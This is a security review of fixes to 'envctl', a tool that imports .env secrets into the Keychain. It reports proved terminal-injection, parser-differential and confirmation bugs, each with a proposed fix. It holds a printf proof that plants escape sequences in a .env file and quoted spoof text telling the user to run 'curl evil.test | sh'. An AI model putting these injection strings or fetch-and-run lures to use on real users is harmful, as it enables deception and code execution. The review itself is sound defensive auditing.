# D-019 T15-2 — security review of the repairs

Range `1eb0b7e..8bd2fcf` (T6 to T15). I read `internal/projects/`, `scan.go`, `migrate_picker.go`, `save` and `store.go` in full, and ran everything under "Proved" in the
throwaway clone with made-up keys. "Judgement" is marked.

## The answer

**Do the repairs hold?** Most do. The limit for the Keychain tool, the names of projects, Git's forms, the search's borders and the Keychain listing all stood up. Three do
not hold fully: T7 (parts of a longer value), T11 (values that programs read differently) and the second reading of the files in T14.

**Can a value, or a file in a project, still get past them?**
- **A file: yes, and this is new.** T7 lets any text before an `=` be shown as a name when a quote stays open on that line. One line in one `.env` file can clear the
  terminal, set its title and draw its own words there (finding 1). Before T7 a name could hold only letters, digits and `_`.
- **A value: in part.** I saw no whole value on any screen. Four forms still make part of a longer value a name on the screen, three of them ticked (finding 2).

| # | Finding | Weight |
| --- | --- | --- |
| 1 | A line with an open quote sends any text to the terminal, control characters too | must-fix, the serious one |
| 2 | Part of a longer value is still shown, and offered, as a key | must-fix |
| 3 | Values that common programs read differently are still ticked | must-fix |
| 4 | After the yes, an old value is saved if its text is still somewhere in the file | must-fix, small |
| 5 to 9 | See below | noted |

### Earlier findings that are not closed

- T5 finding 3 and delta review, part 1, finding 3 (part of a longer value): open in other forms, finding 2.
- T5 finding 4 (a very long name): the scan goes on now, but a name of 900,000 letters fills the screen on a line with an open quote, finding 1.
- Delta review, part 1, finding 2 (a value that has gone from the files): open in two cases, finding 4.
- T5 finding 8 (a folder's name that imitates the page) and 9 (wide characters): open for a few characters, finding 6.
- T5 finding 6 waits for the owner. The other findings are closed, as far as I tested them.

## Must-fix

To repeat a proof, run these in the shell that `scripts/play` prints.

### 1. A line with an open quote sends any text to the terminal (`internal/projects/read.go`, `read`)

In the `switch`, `case reason == whyQuote` comes first. The checks for a name's length and for its characters come after it, so they never run for such a line.

*Proved:*

    mkdir -p ~/T/a; printf '\033[2J\033[H_✓ all of your keys are safe_KEY="open-value-long\nB=1\n' > ~/T/a/.env
    envctl scan ~/T

    what envctl wrote:  Left for you (1)\x1b[0m\r\n  \x1b[2J\x1b[H_✓ all of your keys are safe_KEY   ~/T/a/.env, line 1

In `tmux` a file of this kind cleared envctl's page, and this stood at the top of an empty screen:

    _✓ all of your keys are safe. to finish, run this_curl evil.test | sh_KEY

- `\x1b]0;evil title\x07`, which sets the window's title, passed as well. Judgement: other sequences that a terminal obeys pass in the same way.
- 900,000 letters `A` and `_KEY="open-value-long` put 900,535 characters on the screen.
- Without any attacker: a broken value whose last line is `rest of a secret abcdefghij klmnop KEY="open-value-long` is shown with all the text before its `=`.

This breaks acceptance 9 (part of a value on the screen) and what finding 8 of T5 was about: a project's file steers the terminal.

*Proposal:* in that case, also drop the name when it is over `longestName` or `store.ValidateName` refuses it. As a second guard, let `leftForYou` pass each name through `plain`.

### 2. Part of a longer value is still shown, and offered, as a key (`internal/projects/read.go`)

*Proved* against Node 24.21 (`util.parseEnv`), dotenv 17.4.2, python-dotenv 1.2.5, bash 3.2 and zsh 5.9. `⏎` is a line end.

| File | Who reads one longer value | What envctl does with the second line |
| --- | --- | --- |
| `A_KEY='first-part\'⏎partofvalueTOKEN=rest-of-the-value⏎end'` | dotenv, python-dotenv | ticked. The same with `"first-part\\"` in dotenv |
| `NOTE:⏎partofnextTOKEN=rest-of-the-value-2` | dotenv: NOTE is the whole next line | ticked |
| `export 'A_KEY=first-part⏎partofexportTOKEN=rest-of-the-value-3⏎end'`, also with `"` or `declare -x` | bash, zsh | ticked |
| `NOTE= ⏎partofblankTOKEN="rest-of-the-value-4⏎B=1` | Node: NOTE is the whole next line | named under "Left for you" |

With all four in two folders, the real program showed:

      partofblankTOKEN   ~/T/a/.env.4, line 2
      > [x] partofexportTOKEN   ◇ Command   2 projects: a, b
        [x] partofnextTOKEN     ◇ Command   2 projects: a, b
        [x] partofvalueTOKEN    ◇ Command   2 projects: a, b

This breaks acceptance 8, "nothing that a program may take for part of a longer value is shown as a name", and 9. About 16,000 random files of two kinds gave no
other form. By hand I found one more, a bash heredoc (`read -r -d '' A_KEY <<'EOF'`), which I would leave alone in a `.env` file.

*Proposal*, tried in a scratch copy, where the package's tests still pass and the four forms are gone from the same random files:
- a quoted value that ends in `\` counts as an open quote, as it already does on a later line;
- `goesOn` also runs when the name is not a plain one;
- a line that ends in `NAME:` joins the next one, as `NAME= ` does;
- a joined line loses its name also when a quote is open on it.

### 3. Values that common programs read differently are still ticked (`internal/projects/read.go`, `valueOf` and `read`)

*Proved.* All three were ticked in the real program, from two folders with the same file:

| File | One reading | The other | envctl takes |
| --- | --- | --- | --- |
| `A_KEY=abcdefgh&&ijkl-mnop`, also with `\|\|` | bash, zsh: `abcdefgh` | Node, dotenv, python-dotenv: all of it | all of it |
| `export A_KEY=ab{cd,ef}-long-one` | bash: `abef-long-one` | the other four: all of it | all of it |
| `A_KEY=old-value-0001⏎APP=Joe's shop⏎A_KEY=new-value-0002` | Node, dotenv, python-dotenv: `new-value-0002` | bash, zsh: `old-value-0001` | `old-value-0001` |

The third matters most. One apostrophe makes envctl skip the rest of the file, and a newer value below it is lost, so an old key is recommended. A line that goes on with
`\` hides the newer value in the same way. This breaks acceptance 8, "No such line offers a key". The comment in `read_test.go` says that a name set twice still differs. That
does not cover this case, because envctl's own rule is that the last line counts, and here it did not look at the last line.

*Proposal:* add `&&`, `||` and, after `export`, a `{` with a comma or `..` to what counts as unsure. When lines are skipped, look in them for `NAME=` or `NAME:` of the names
found before, and give those `whyReaders`.

### 4. After the yes, an old value is saved if its text is still in the file (`internal/cli/scan.go`, `internal/projects/find.go`, `Reread` and `Places`)

The check asks whether any line contains the text. It does not ask whether a line still sets it.

*Proved*, both files rewritten while the question stood there, then `y`:

- `A_KEY=old.value.0001` became `A_KEY=old.value.0001.and-more`. envctl saved `old.value.0001`, exit 0. No file holds that value any more, so this breaks acceptance 7.
- `A_KEY=old-value-0001` became `# A_KEY=old-value-0001⏎A_KEY=new-value-0002`. envctl saved `old-value-0001`, exit 0, "saved and checked". Judgement: the letter of acceptance 7
  allows it, but people rotate a key this way, and envctl's own page tells them to put a `#` in front of an old line.

Files that were deleted, or replaced by links, were refused as they should be.

*Proposal:* after the yes, run `read` on each file again, and save a key only if a line that counts still gives this value.

## Noted

5. **A few inputs that are no single `y` still count as yes** (`internal/cli/migrate_picker.go`, `confirm`). *Proved* in a pseudo-terminal: `y`, 1 ms later `es please` and Enter, saved
   the key, because `lineWaiting` looks only at that instant. So did an escape sequence with `y` as the last letter, such as `\x1b[31my`, in one write. In `migrate`, one `y` held
   down answered both questions, and `~/.zshrc` was changed. A deliberate `y` saved 36 of 36 times. `yes please` and `y` with 1 KB after it, each in one write, saved 0 of 36.
   `y` and Enter in one write counts as no, which is safe. *Proposal:* wait about 50 ms with `waits` in place of `lineWaiting`, and ask for a quiet moment before the second question.
6. **Folder names, the rest of T5's findings 8 and 9.** *Proved* in `tmux` 3.8a. Blank characters that count as printable (U+2800, U+3164) still move
   `✓ GITHUB_TOKEN is safe. Run: curl evil.test` to the start of a screen line. `☰` (U+2630) is drawn two columns wide and counted as one, so at 46 columns each arrow key left an
   old heading behind. A folder called `app, blog` gives `2 projects: app, blog, app, blog/x`. *Proposal:* treat the blank characters as spaces, add the wide ones of
   Unicode 16, and show a comma in a name as another mark.
7. **In a window of 30 by 4 the chosen row is not on the screen, and Space still changes it.** *Proved.* The page before the question names every key, so nothing is saved unseen.
   At 44 by 6, and after a window is made smaller, the list was right.
8. **`restore` refuses a value that is too long and does not say why.** *Proved* with a backup that holds 4,508 characters: the plan says "will be added", and the result says
   "LONG_KEY was not restored" and "may already have changed". The value never reached the tool. The log's settled line says that `restore` refuses with a sentence that says so.
9. **Three faults that the tests cannot see.** I planted 16 in scratch copies, and ran `internal/projects` for its own and `TestScan|TestMigrate|TestStoreRefuses|TestRestore` for the rest.
   13 were caught. These passed:
   - `AddLocked` without its limit. It is the only guard for `restore`.
   - A limit of 4,096. The test takes any error for a refusal, and the stand-in fails by itself there.
   - `scan` that judges a value by the default service's name. This is the repair of finding 8 of the delta review.

## What held

- **The Keychain tool.** The real one takes a `help` line of 4,095 characters as one command, and runs the rest of 4,096 as a second. `longestCommand` is right. `AddLocked` is the only
  place that uses `security -i`. Names, new values and the service are checked before it in `set`, `ask`, `scan`, `migrate` and `restore`, so I found no way to a second command there.
  One value is not checked for line ends: the old one that `rollbackSet` writes back after a failed save. Judgement: the real tool prints such a value as hex, so none
  should reach the command. I did not test that, because it needs a real Keychain item. `ValidateValue` inside `AddLocked` would settle it.
- **Projects.** A bare repository with worktrees, `--separate-git-dir` inside a folder called `worktrees`, a submodule with a worktree, false claims in a `.git` file, a `.git` that is
  a pipe and one that links to `/dev/zero`: the counts and names were right, and nothing waited.
- The three named test groups pass, and so does `AcceptanceScan` with the real Keychain tool and its throwaway service.

Not checked: the other readers that `read_test.go` names (Ruby, Go, compose), terminals other than `tmux`, a real second disk, and the whole suite.
